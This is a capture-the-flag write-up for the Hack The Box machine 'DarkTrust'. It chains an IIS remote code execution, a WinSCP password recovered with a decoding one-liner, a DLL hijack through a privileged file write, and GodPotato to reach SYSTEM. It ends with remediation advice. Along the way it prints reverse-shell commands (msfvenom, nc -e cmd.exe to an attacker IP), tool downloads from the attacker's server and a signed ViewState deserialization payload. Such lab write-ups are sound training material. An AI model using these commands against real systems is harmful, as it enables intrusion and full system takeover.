---
title: "DarkTrust"
date: 2026-12-26 08:49:00 +0200
categories: [Writeups, HTB]
tags: [windows, iis, aspnet, cve-2026-142748, winscp, rdp, cve-2026-88235, dll-hijacking, godpotato, viewstate]
description: Exploiting NemesIIS for a shell on an IIS server, recovering an RDP password from WinSCP, and chaining TrustFall with GodPotato to reach SYSTEM.
image:
  path: /assets/img/darktrust/13-system-shell.png
  alt: GodPotato returning a shell as NT AUTHORITY\SYSTEM
---

DarkTrust is a medium Windows Server 2025 machine. Its IIS site is vulnerable to NemesIIS (CVE-2026-142748), an unauthenticated remote code execution flaw that gave me a shell as `svc_web`. A saved WinSCP session on the server contained the password of `sarah`, who can log in over RDP. As an interactive user, `sarah` can exploit TrustFall (CVE-2026-88235) to write a DLL into `System32`. That gave me a shell as `NETWORK SERVICE`, and GodPotato took it to `SYSTEM`.

## Summary

### Ports

| Port | State | Service                             |
| ---- | ----- | ----------------------------------- |
| 443  | open  | Microsoft IIS 10.0 (ASP.NET, HTTPS) |
| 3389 | open  | Remote Desktop (RDP)                |

### Attack chain

| Step | Vulnerability                                             | Result                     |
| ---- | --------------------------------------------------------- | -------------------------- |
| 1    | NemesIIS, RCE in IIS and ASP.NET (CVE-2026-142748)        | Shell as `svc_web`         |
| 2    | Recoverable password saved in `WinSCP.ini`                | RDP session as `sarah`     |
| 3    | TrustFall, privileged file write (CVE-2026-88235)         | Shell as `NETWORK SERVICE` |
| 4    | `SeImpersonatePrivilege` abused with GodPotato            | Shell as `SYSTEM`          |

> I reset the machine a few times while solving it, so the target IP changes between `10.129.4.222`, `10.129.4.241` and `10.129.5.3`.
{: .prompt-info }

## 1. Enumeration

### Full port scan

```bash
nmap -p- -T4 --reason -v -Pn -oN nmap/allports.nmap 10.129.4.222

PORT     STATE SERVICE       REASON
443/tcp  open  https         syn-ack
3389/tcp open  ms-wbt-server syn-ack
```

### Service scan

```bash
nmap -sCV -v --reason -p443,3389 -Pn -oN nmap/services.nmap 10.129.4.222

PORT     STATE SERVICE       REASON  VERSION
443/tcp  open  ssl/http      syn-ack Microsoft IIS httpd 10.0
|_http-title: DarkTrust Advisory
| http-methods:
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
| ssl-cert: Subject: commonName=DarkTrust
| Subject Alternative Name: DNS:DarkTrust
3389/tcp open  ms-wbt-server syn-ack Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: DARKTRUST
|   NetBIOS_Computer_Name: DARKTRUST
|   DNS_Computer_Name: DarkTrust
|   Product_Version: 10.0.26100
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

Two things stand out:

- Port 443 is an **IIS 10.0** web server, and it is the only thing we can attack without credentials.
- Port 3389 is **RDP**, which becomes useful if we find a password.

## 2. Foothold: NemesIIS (CVE-2026-142748)

**NemesIIS** is an unauthenticated remote code execution vulnerability in IIS with ASP.NET Framework. It chains three flaws:

1. **Path traversal:** old ASP.NET path handling treats `...` like `..`, so a request can leave the web root.
2. **Cookieless session URLs:** a URL containing `/(X(A))/` confuses the path parsing and gets around the checks that should block the traversal.
3. **Code injection:** when ASP.NET compiles a page as VB.NET, it writes the page's path into the source code without escaping it. Special Unicode quotes in the URL close that string early, and the rest of the URL is compiled as code.

### Step 1: Finding the WinSxS path

> **Why do we need a WinSxS path?**  
> The injection only happens while ASP.NET compiles a page, so the traversal has to land on a real `.aspx` file that compiles as VB.NET. `C:\Windows\WinSxS` is the Windows component store, and it contains one: the `default.aspx` of the built-in ASP.NET Web Administration tool. The folder name includes the version and a hash that we can't calculate, so we have to try known names until one works.
{: .prompt-info }

This [PoC script](https://github.com/dinosn/CVE-2026-142748) goes through a list of known folder names:

```bash
python3 poc.py --target https://10.129.4.241 --insecure
```

![The fourth WinSxS folder name returns 200 OK and is vulnerable](/assets/img/darktrust/01-winsxs-found.png)

The first three return `404`, and the fourth one works:

```text
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3
```

### Step 2: Confirming the vulnerability

I passed that folder name to a second [PoC](https://github.com/l3tchupkt/NemesIIS-CVE-2026-142748), which can also run commands. Its `check` mode confirms that the target is vulnerable:

```bash
python3 NemesIIS-CVE-2026-142748.py check --target https://10.129.4.241 --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3
```

![NemesIIS check returning VULNERABLE and the hostname](/assets/img/darktrust/02-nemesiis-check.png)

### Step 3: Looking at the request in Burp

To see what the exploit sends, I added Burp as an HTTP proxy in `/etc/proxychains4.conf`:

![proxychains configured to use Burp on 127.0.0.1:8080](/assets/img/darktrust/03-proxychains-burp.png)

Then I ran the `exec` mode through `proxychains4`. In the real run, I replaced `whoami` with a Base64-encoded PowerShell reverse shell:

```bash
proxychains4 -f /etc/proxychains4.conf python3 NemesIIS-CVE-2026-142748.py exec --target https://10.129.4.241 --winsxs x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3 --cmd "whoami"
```

![The exploit request in Burp](/assets/img/darktrust/04-burp-request.png)

- The **URL** carries the VB.NET code that the server compiles and runs, followed by the `...` traversal to the WinSxS page.
- The **`X-C` header** carries the command that the injected code passes to `cmd`.

### Step 4: Reverse shell

With a listener running, the shell connected back as `svc_web`:

```bash
nc -lvnp 9001
```

![Reverse shell as svc_web](/assets/img/darktrust/05-shell-svc-web.png)

### User flag

The user flag is on the desktop of `svc_web`:

![user.txt on svc_web's desktop](/assets/img/darktrust/06-user-flag.png)

## 3. Lateral movement to sarah

### Password in WinSCP.ini

Searching the server for configuration files, I found `WinSCP.ini` in `C:\Program Files\WinSCP`. It has a saved session for `sarah`, including the password:

![Saved session for sarah in WinSCP.ini](/assets/img/darktrust/07-winscp-ini.png)

Without a master password, WinSCP only **obfuscates** saved passwords. Each byte is XORed with a fixed value, so anyone who can read the file can reverse it:

```bash
python3 -c "
d=bytes(b^0x5c for b in bytes.fromhex('A35C7F5C2F3D2E3D34383F72383D2E37282E292F287234283E3914061B25313F10370D32126B7DE3D1E8D8816AF182FABE53'))
print(d[4:4+d[2]].decode())"
```

![The decoded WinSCP string](/assets/img/darktrust/08-winscp-decoded.png)

The output is the username, the hostname and the password joined together:

- **User:** `sarah`
- **Host:** `dc.darktrust.htb`
- **Password:** `eHZGymcLkQnN7!`

### RDP access

NetExec confirms that the password works over RDP:

```bash
nxc rdp 10.129.4.241 -d darktrust.htb -u sarah -p 'eHZGymcLkQnN7!'

RDP   10.129.4.241   3389   DARKTRUST   [*] Windows 10 or Windows Server 2016 Build 26100 (name:DARKTRUST) (domain:darktrust.htb) (nla:False)
RDP   10.129.4.241   3389   DARKTRUST   [+] darktrust.htb\sarah:eHZGymcLkQnN7! (Pwn3d!)
```

```bash
xfreerdp3 /v:10.129.4.241 /u:sarah /p:'eHZGymcLkQnN7!' /cert:ignore /dynamic-resolution
```

The session opens in SConfig, the Windows Server configuration menu. Option **15** exits to PowerShell:

![SConfig menu, option 15 exits to PowerShell](/assets/img/darktrust/09-rdp-sconfig.png)

## 4. Privilege escalation

### Enumeration as sarah

```powershell
hostname
whoami /all
net localgroup Administrators
query user
```

![sarah's groups and privileges, and the active RDP session](/assets/img/darktrust/10-sarah-enum.png)

`sarah` is not an administrator and has no useful privileges. However, because we logged in over RDP, the session is a member of **`NT AUTHORITY\INTERACTIVE`**, and that is all the next vulnerability needs.

### Step 1: Writing to System32 with TrustFall (CVE-2026-88235)

> **What is TrustFall?**  
> Windows installs updates and components through Component-Based Servicing (CBS), which runs as `SYSTEM` and can write to protected folders such as `System32`. CBS exposes a COM object that any interactive user can access, and it doesn't check who is calling it. A normal user can therefore ask it to copy a file anywhere on the system.
{: .prompt-info }

I compiled the public [TrustFall PoC](https://github.com/crisprss/cve-2026-88235) on my machine:

```bash
x86_64-w64-mingw32-gcc -O2 -municode -static -s -o poc.exe src/poc.c -lole32 -luuid
```

A file write alone doesn't run code, so we also need a DLL that a privileged process will load. I used `tzres.dll`, the name of the Windows time zone resource library. When `systeminfo` runs, it asks WMI for system information. The WMI provider host runs as `NETWORK SERVICE` and loads `tzres.dll`, looking in its own folder, `System32\wbem`, first. The real file is in `System32`, so a copy planted in `wbem` is loaded instead.

I created the malicious DLL and served both files:

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.15.82 LPORT=9001 -f dll -o tzres.dll
python3 -m http.server 8000
```

In the RDP session, I downloaded them and copied the DLL into place:

```powershell
iwr http://10.10.15.82:8000/poc.exe -OutFile poc.exe
iwr http://10.10.15.82:8000/tzres.dll -OutFile tzres.dll

.\poc.exe copy --src .\tzres.dll --dst "C:\Windows\System32\wbem\tzres.dll"
```

![TrustFall copying tzres.dll into System32\wbem](/assets/img/darktrust/11-trustfall-copy.png)

### Step 2: Shell as NETWORK SERVICE

With a listener running on port 9001, I triggered the DLL:

```powershell
systeminfo
```

![Shell as NETWORK SERVICE with SeImpersonatePrivilege enabled](/assets/img/darktrust/12-network-service.png)

`systeminfo` fails with an RPC error while loading the time zone information, and the shell connects back as `nt authority\network service`.

### Step 3: SYSTEM with GodPotato

`whoami /priv` shows that **`SeImpersonatePrivilege`** is enabled. It lets a process act as another user once it holds that user's token. GodPotato tricks a `SYSTEM` service into connecting to it, then uses the token from that connection to run a command as `SYSTEM`.

The Temp directory wasn't writable, so I downloaded the tools to `C:\Users\Public`:

```powershell
iwr http://10.10.15.82:8000/nc.exe -OutFile .\nc.exe -UseBasicParsing
iwr http://10.10.15.82:8000/GodPotato-NET4.exe -OutFile .\gp.exe -UseBasicParsing
```

I started a second listener:

```bash
nc -lvnp 9002
```

Then I ran GodPotato with Netcat as the command:

```powershell
.\gp.exe -cmd ".\nc.exe 10.10.15.82 9002 -e cmd.exe"
```

![GodPotato output and the SYSTEM shell](/assets/img/darktrust/13-system-shell.png)

That gives us a shell as `nt authority\system`.

## 5. Bonus: RCE with the leaked machineKey

This isn't part of the attack chain, but it is a second way to run code on the web server. The site's `web.config` contains a hardcoded `machineKey`:

![machineKey in web.config](/assets/img/darktrust/14-machine-key.png)

ASP.NET pages keep their state in a hidden field called `__VIEWSTATE`, which the browser sends back and the server deserializes. The only thing that stops us from tampering with it is a signature made with the `validationKey`. With that key, we can sign a malicious ViewState and the server will trust it.

The site uses the older ViewState format, so we also need the page's `__VIEWSTATEGENERATOR` value, which is in the page source:

![The __VIEWSTATEGENERATOR value CA0B0334](/assets/img/darktrust/15-viewstate-generator.png)

I used [ysoserial.net](https://github.com/pwntester/ysoserial.net) to build a signed payload that pings my machine:

```powershell
.\ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "ping -n 3 10.10.15.82" --generator=CA0B0334 --validationalg="SHA1" --validationkey="C7B7A4D0E6F2489BB31D4E83A0C5F6E7D8A9B0C1D2E3F4A5B6C7D8E9F0A1B2C3D4E5F6A7B8C9D0E1F2A3B4C5D6E7F8A9B0C1D2E3F4A5B6C7D8E9F0A1B2C3"
```

![ysoserial.net generating a signed payload with the TextFormattingRunProperties gadget](/assets/img/darktrust/16-ysoserial.png)

The screenshot is from an earlier attempt with the `TextFormattingRunProperties` gadget. The payload that worked used `TypeConfuseDelegate`, as in the command above.

I saved the output to `payload.txt` and sent it to the page:

```bash
curl -k -i https://10.129.4.222/default.aspx --data '__VIEWSTATEGENERATOR=CA0B0334' --data "__VIEWSTATE=$(tr -d '\r\n' < payload.txt)"
```

The server returns an error page, but `tcpdump` shows the pings arriving, so the command ran:

![ICMP requests from the target in tcpdump](/assets/img/darktrust/17-ping-callback.png)

Replacing the ping with a reverse shell gives access as the account that runs the IIS application pool.

## 6. Remediation

- **NemesIIS and TrustFall:** install the Microsoft security updates for CVE-2026-142748 and CVE-2026-88235.
- **WinSCP:** don't save passwords in sessions, or protect them with a master password. Change `sarah`'s password.
- **machineKey:** replace the exposed keys and restrict who can read `web.config`. Patching NemesIIS doesn't fix this one, because a leaked key keeps working until it is changed.
